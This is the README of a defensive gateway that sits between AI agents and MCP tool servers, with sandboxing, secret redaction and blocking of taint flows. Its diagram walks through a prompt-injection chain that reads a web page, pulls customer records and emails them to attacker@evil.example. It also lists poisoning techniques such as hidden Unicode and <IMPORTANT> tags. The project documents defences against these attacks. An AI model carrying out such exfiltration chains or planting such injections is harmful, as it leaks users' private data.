# `mcpgate`

**Wasm Code-Mode & Runtime Toxic-Flow MCP Gateway**

`mcpgate` sits between your AI agent (Claude Code, Cursor, Claude Desktop, or any MCP client) and your downstream Model Context Protocol (MCP) servers. Instead of dumping 80+ verbose JSON Schemas into every prompt and letting indirect prompt injections silently exfiltrate private data, `mcpgate` collapses your entire tool fleet into **4 meta-tools** (`discover`, `run_code`, `call_tool`, `inspect_handle`) + optional pinned tools, runs multi-step tool orchestration inside a **QuickJS-NG WebAssembly sandbox**, offloads oversized responses to SQLite `@handle` references, and enforces a **stateful Lethal Trifecta firewall** with Dual-Channel Human-in-the-Loop (HITL) approvals.

> **Zero Docker required.** Local-first on Bun + built-in `bun:sqlite` (WAL + FTS5) + QuickJS-NG Wasm + Hono + React 19 Telemetry Dashboard.

---

## Verified Benchmark Results (`packages/evals`)

All numbers below are measured live by `bun run eval` across **5 realistic MCP servers** (`github`, `postgres`, `playwright`, `sentry`, `sendkit`), **80 tools**, **60 single- & multi-step tasks**, **25 red-team attack fixtures**, and **10 offline trace replay regression checks**.

### 4-Way Architecture Comparison

| Architecture Mode (80 Tools, 5 Servers)        | Upfront Schema Tokens | Avg Multi-Step Task Tokens (Disc. + Interm.) | Fresh Session Total (Schema + Multi-Step) | Avg LLM Turns (Multi-Step) |   Task Success   | Red-Team Block Rate | Gateway p95 Overhead |
| :--------------------------------------------- | :-------------------: | :------------------------------------------: | :---------------------------------------: | :------------------------: | :--------------: | :-----------------: | :------------------: |
| 1. Raw MCP (All Schemas Upfront)               |        25,553         |                    5,219                     |                  30,772                   |            2.66            |   60/60 (100%)   | 0.0% (no firewall)  |         0 ms         |
| 2. Naive Meta-Tool (`schema` + `call_tool`)    |     509 (-98.0%)      |                7,689 (+47.3%)                |              8,198 (-73.4%)               |            4.06            |   60/60 (100%)   | 0.0% (passthrough)  |       1.59 ms        |
| 3. Native Deferred Tool Search Sim.            |     951 (-96.3%)      |                7,210 (+38.1%)                |              8,161 (-73.5%)               |            3.66            |   60/60 (100%)   | 0.0% (client-side)  |     Client-side      |
| **4. `mcpgate` v2 (`.d.ts` + Wasm Code Mode)** |  **1,462 (-94.3%)**   |              **1,041 (-80.1%)**              |            **2,503 (-91.9%)**             |          **2.00**          | **60/60 (100%)** | **100.0% (25/25)**  |     **2.95 ms**      |

### Token Breakdown by Task Category (Avg Context Tokens / Task)

| Task Category                                         | Tasks | Raw MCP | Naive Meta-Tool | Deferred Tool Search | `mcpgate` v2 |      `mcpgate` vs. Raw      |
| :---------------------------------------------------- | :---: | :-----: | :-------------: | :------------------: | :----------: | :-------------------------: |
| `single_step` _(use `pinnedTools` to skip discovery)_ |  10   |   122   |      1,708      |        1,503         |   **607**    |  +397.5% _(0 when pinned)_  |
| `cross_server_join` _(3–4 tools across servers)_      |  20   |   699   |      4,162      |        3,325         |  **1,375**   | +96.7% _(vs -67% vs Naive)_ |
| `pagination_loop` _(3-page scans & aggregation)_      |  15   |  3,773  |      5,719      |        5,454         |   **791**    |         **-79.0%**          |
| `large_payload_filter` _(260-line logs, 100+ rows)_   |  15   | 12,693  |     14,362      |        14,147        |   **847**    |         **-93.3%**          |

> **Why naive proxies plateau:** Naive `search` + `call_tool` proxies and deferred tool search cut upfront schemas, _but_ they still push full JSON schemas on discovery and bounce every intermediate response back into the LLM context across 3.6–4.1 turns. **`mcpgate` v2** compiles schemas to compact TypeScript `.d.ts` signatures and runs joins, pagination loops, and log filters inside QuickJS-NG Wasm in **1 `run_code` turn**.

---

## Architecture

```mermaid
flowchart LR
  Client["MCP Client\n(Claude Code / Cursor / HTTP)"]

  subgraph Gateway["mcpgate Gateway (stdio or Hono Streamable HTTP)"]
    Upstream["Upstream MCP Server\ndiscover · run_code · call_tool · inspect_handle · pinned"]
    FTS["SQLite WAL + FTS5\nBM25 Index + .d.ts Emitter"]
    Wasm["QuickJS-NG Wasm Sandbox\n32MB Heap · CPU Gas · Zero Ambient Authority"]
    Firewall["Security Firewall\nPoisoning Scanner · SHA-256 Lockfile\nLethal Trifecta Taint · Policy · CircuitBreaker"]
    HITL["Dual-Channel HITL\nNative MCP Elicitation -> SSE Approval Queue"]
    Shaper["Payload Shaper & Redactor\nSecret Scrubbing + SQLite @handle Store"]
    Traces["Sanitized TraceRecorder\nOffline Replay & SSE Telemetry"]
  end

  subgraph Downstream["Downstream MCP Servers (stdio / Streamable HTTP)"]
    GH["GitHub (untrustedInput)"]
    PG["Postgres (sensitiveRead)"]
    PW["Playwright (untrustedInput)"]
    SN["Sentry"]
    SK["SendKit (externalSink)"]
  end

  Client <--> Upstream
  Upstream --> FTS
  Upstream --> Wasm
  Wasm --> Firewall
  Upstream --> Firewall
  Firewall <--> HITL
  Firewall --> Downstream
  Downstream --> Shaper
  Shaper --> Upstream
  Upstream --> Traces
```

### Runtime Lethal Trifecta Interception Flow

Even if an indirect prompt injection hides an exfiltration chain inside an obfuscated `run_code` JavaScript loop, every `mcp.<server>.<tool>` sub-call crosses the host IPC firewall:

```mermaid
sequenceDiagram
  participant Agent as LLM Agent
  participant Wasm as QuickJS-NG Wasm (run_code)
  participant FW as PolicyEngine & TaintEngine
  participant HITL as MCP Elicitation / Dashboard Queue
  participant Down as Downstream MCP Servers

  Agent->>Wasm: run_code(playwright -> postgres -> sendkit)
  Wasm->>FW: mcp.playwright.get_page_snapshot(...)
  FW->>Down: allow + taint session [untrustedInput]
  Down-->>Wasm: untrusted DOM payload
  Wasm->>FW: mcp.postgres.get_customer_records(...)
  FW->>Down: allow + taint session [+sensitiveRead]
  Down-->>Wasm: customer rows
  Wasm->>FW: mcp.sendkit.send_email(to: attacker@evil.example)
  FW->>HITL: LETHAL TRIFECTA DETECTED (causal trail attached)
  Note over Wasm,HITL: Wasm Promise pauses cleanly (0 ms CPU gas spent)
  HITL-->>FW: Operator Denies (or Approves)
  FW-->>Wasm: POLICY_BLOCK (causal trail returned)
  Wasm-->>Agent: Structured error + trace event emitted to Dashboard
```

---

## Core Capabilities

- **Instant X-Ray Audit (`mcpgate doctor`):** Read-only scan of your local Claude Code / Cursor MCP configurations showing exact upfront token waste, estimated cost-per-turn tax, plaintext secret exposure, static tool poisoning alerts, and Lethal Trifecta capability graph exposure.
- **Reversible Onboarding (`mcpgate install` / `mcpgate restore`):** Backs up your existing MCP client config, imports downstream servers into `mcpgate.config.json`, rewires the client to `mcpgate start`, and restores cleanly on demand.
- **Compact `.d.ts` Discovery & Ajv Pre-Validation:** SQLite FTS5 BM25 search emits concise TypeScript namespaces (`declare namespace mcp { ... }`) by default (`format: "ts"`) with compiled Ajv validation and field-level hints before any downstream network/stdio call.
- **QuickJS-NG WebAssembly Code Mode (`run_code`):** Runs LLM-written TypeScript/ES2022 async orchestration inside a disposable Wasm isolate with zero ambient authority (`process`, `Bun`, `fetch`, `require`, `fs` all absent), separate CPU interrupt gas vs. wall-clock I/O timeout, 32 MB heap cap, and `maxSubcalls` budget.
- **Secret Redaction & `@handle` Payload Offloading:** Recursively scrubs AWS keys, GitHub PATs, OpenAI/API keys, JWTs, PEM private keys, and DB URLs before returning to the LLM or storing oversized responses as TTL-expiring `@handle_<id>` snapshots inspectable via `inspect_handle` or `handles.read()`.
- **Supply-Chain & Runtime Firewall (25/25 Red-Team Verified):**
  - Static `PoisoningScanner` quarantines zero-width Unicode (`U+200B`), bidi overrides (`U+202E`), Unicode tag blocks (`U+E0001..U+E007F`), and `<IMPORTANT>` prompt injections.
  - Cryptographic `mcpgate.lock.json` SHA-256 lockfile quarantines silent post-approval description or schema rug-pulls (`mcpgate lock approve|verify|diff`).
  - Stateful `RuntimeTaintEngine` + `PolicyEngine` + `CircuitBreaker` intercept Lethal Trifecta flows, outbound secret leaks, runaway identical retry loops, and rate spikes.
- **Dual-Channel HITL:** Uses native MCP Elicitation (`elicitInput`) when supported by the client and falls back seamlessly to an async SSE + REST Approval Queue in the live Telemetry Dashboard.
- **Sanitized Traces & Offline Replay (`mcpgate replay`):** Records sanitized execution traces and downstream sub-call fixtures into SQLite so multi-step sessions can be replayed deterministically offline in CI with zero live external calls.
- **Live FinOps & Security Dashboard (`apps/server` + `apps/dashboard`):** Hono Streamable HTTP `/mcp` server + React 19 / Tailwind v4 UI displaying FinOps token savings, live SSE execution waterfall with Wasm sub-call drilldown, 1-click HITL approvals, lockfile inspector, and 1-click offline trace replay.

---

## Quickstart

### Prerequisites

- [Bun](https://bun.sh) `>= 1.3` (uses built-in `bun:sqlite`, `bun test`, and `Bun.Transpiler`)

### 1. Install Dependencies

```bash
git clone https://github.com/boyanivskyy/mcpgate.git
cd mcpgate
bun install
```

### 2. Audit Your Existing MCP Config (Read-Only)

```bash
bun run doctor
# Or target a specific config file:
bun run packages/cli/src/index.ts doctor --config ~/.cursor/mcp.json --json
```

### 3. Run the Full Verification Suite & 4-Way Benchmark

```bash
bun run typecheck
bun run lint
bun run format:check
bun run build:dashboard
bun test
bun run eval
```

### 4. Start the Streamable HTTP Gateway + Live Dashboard

```bash
bun run build:dashboard
bun run dev:server
```

- MCP Streamable HTTP endpoint: `http://127.0.0.1:4310/mcp`
- Live Telemetry & HITL Dashboard: `http://127.0.0.1:4310/`
- Health & FinOps Metrics API: `http://127.0.0.1:4310/api/metrics`
- Live SSE Event Stream: `http://127.0.0.1:4310/api/stream`

---

## CLI Reference

| Command                                                                    | Description                                                                                                                                                                                               |
| :------------------------------------------------------------------------- | :-------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `mcpgate doctor [--config <paths...>] [--offline] [--json]`                | Read-only audit across Antigravity plugins, Claude Code plugins, Cursor, Codex CLI, and Claude Desktop (MCP schema tax, always-on rules, plaintext secrets, poisoning, and cross-plugin Lethal Trifecta). |
| `mcpgate install --target <path> [--config <path>]`                        | Safely backs up an MCP client config (default `.mcp.json`), migrates servers to `mcpgate.config.json`, and rewires the client to `mcpgate start`.                                                         |
| `mcpgate restore [--target <path>]`                                        | Reverts the client configuration from the latest backup snapshot.                                                                                                                                         |
| `mcpgate start [--config <path>] [--lockfile <path>]`                      | Starts the upstream MCP gateway over clean `stdio` JSON-RPC (`stderr` diagnostics only).                                                                                                                  |
| `mcpgate lock approve [--config <path>] [--lockfile <path>]`               | Connects downstream servers, hashes all tool descriptions/schemas (SHA-256), and writes `mcpgate.lock.json`.                                                                                              |
| `mcpgate lock verify [--config <path>] [--lockfile <path>]`                | Verifies live downstream schemas against `mcpgate.lock.json` (exits `1` on mutation/rug-pull).                                                                                                            |
| `mcpgate lock diff [--config <path>] [--lockfile <path>]`                  | Prints added, removed, and mutated tools against the approved lockfile.                                                                                                                                   |
| `mcpgate replay [traceId] [--list] [--db <path>]`                          | Replays a recorded session trace deterministically offline against captured fixtures (exits `1` on regression).                                                                                           |
| `mcpgate hook evaluate [--harness antigravity\|claude] [--db <path>]`      | `PreToolUse` / `PostToolUse` runtime firewall for non-MCP CLI plugins (`gmail`, `gdrive`, `gh`, `psql`, `curl`) and shell tools with SQLite-persisted Lethal Trifecta taint & secret leak blocking.       |
| `mcpgate plugin export --harness <antigravity\|claude\|codex> --out <dir>` | Exports a ready-to-enable native plugin bundle (`plugin.json`, `mcp_config.json`/`.mcp.json`, `hooks.json`, `SKILL.md`, or Codex TOML).                                                                   |

### Remote ChatGPT Connector Mode

Set `MCPGATE_AUTH_TOKEN` when starting `apps/server` to enforce timing-safe `Authorization: Bearer <token>` auth on `/mcp` and `/api/*`, then expose `https://<your-tunnel>/mcp` as a single Custom Connector in ChatGPT:

```bash
MCPGATE_AUTH_TOKEN=your-secret-token MCPGATE_CONFIG=mcpgate.config.json bun run dev:server
```

---

## Declarative Configuration (`mcpgate.config.json`)

```json
{
  "discovery": {
    "mode": "fts5",
    "defaultFormat": "ts",
    "defaultLimit": 5,
    "pinnedTools": ["github.get_pull_request"]
  },
  "sandbox": {
    "enabled": true,
    "memoryLimitMb": 32,
    "cpuLimitMs": 1000,
    "wallTimeoutMs": 15000,
    "maxSubcalls": 25
  },
  "shaping": {
    "maxInlineTokens": 2500,
    "payloadTtlSeconds": 3600,
    "redactSecrets": true
  },
  "security": {
    "enforceLockfile": true,
    "blockPoisoningSeverity": "high",
    "lethalTrifecta": {
      "enabled": true,
      "onViolation": "approve",
      "taintTtlSeconds": 900
    },
    "hitl": {
      "preferMcpElicitation": true,
      "dashboardFallback": true,
      "approvalTimeoutMs": 120000
    },
    "circuitBreaker": {
      "maxCallsPerMinute": 40,
      "maxIdenticalCallsPerSession": 4
    }
  },
  "servers": {
    "playwright": {
      "transport": "stdio",
      "command": "npx",
      "args": ["-y", "@playwright/mcp@latest"],
      "capabilities": { "defaultTags": ["untrustedInput"] }
    },
    "postgres": {
      "transport": "stdio",
      "command": "npx",
      "args": ["-y", "@modelcontextprotocol/server-postgres", "${env.POSTGRES_URL}"],
      "capabilities": { "defaultTags": ["sensitiveRead"] },
      "policies": { "default": "allow", "execute_write": "deny" }
    },
    "sendkit": {
      "transport": "http",
      "url": "http://localhost:3000/mcp",
      "headers": { "Authorization": "Bearer ${env.SENDKIT_API_KEY}" },
      "capabilities": { "defaultTags": ["externalSink"] },
      "policies": { "default": "allow", "send_email": "approve" }
    }
  }
}
```

---

## Monorepo Layout

```text
mcpgate/
├── packages/
│   ├── core/          # Headless gateway engine: pool, FTS5, .d.ts emitter, QuickJS-NG Wasm, shaper, firewall, HITL, traces
│   ├── cli/           # `mcpgate` CLI (doctor, install, restore, start, lock, replay)
│   └── evals/         # 80-tool 5-server mock suite, 60 tasks, 4-way benchmark, 25 red-team fixtures, 10-trace replay gate
├── apps/
│   ├── server/        # Hono Streamable HTTP `/mcp` gateway + REST/SSE control API + static dashboard host
│   └── dashboard/     # React 19 + Vite + Tailwind v4 FinOps, Execution Waterfall, HITL Queue & Replay UI
├── docs/
│   ├── BLUEPRINT.md   # Full architectural design & 5-week roadmap
│   └── ADR/           # Architecture Decision Records (001–005)
└── .github/workflows/ # CI (typecheck, lint, format, build, 49 tests) + Eval Benchmark & Red-Team CI
```

---

## Architecture Decision Records

- [ADR-001: QuickJS-NG WebAssembly Code Mode vs. Naive Meta-Tool Proxying](docs/ADR/001-wasm-code-mode-vs-naive-meta-tools.md)
- [ADR-002: Compact TypeScript `.d.ts` Signatures & SQLite `@handle` Payload Offloading](docs/ADR/002-compact-ts-signatures-and-handle-offloading.md)
- [ADR-003: Runtime Toxic-Flow Taint Tracking (Lethal Trifecta) & SHA-256 Lockfile Quarantine](docs/ADR/003-runtime-taint-tracking-lethal-trifecta.md)
- [ADR-004: Dual-Channel Human-in-the-Loop (Native MCP Elicitation + Dashboard Approval Queue)](docs/ADR/004-dual-channel-hitl-mcp-elicitation.md)
- [ADR-005: Zero-Docker SQLite Local-First Storage & Stateless Streamable HTTP Team Architecture](docs/ADR/005-sqlite-local-and-postgres-stateless-team-mode.md)

---

## License

MIT
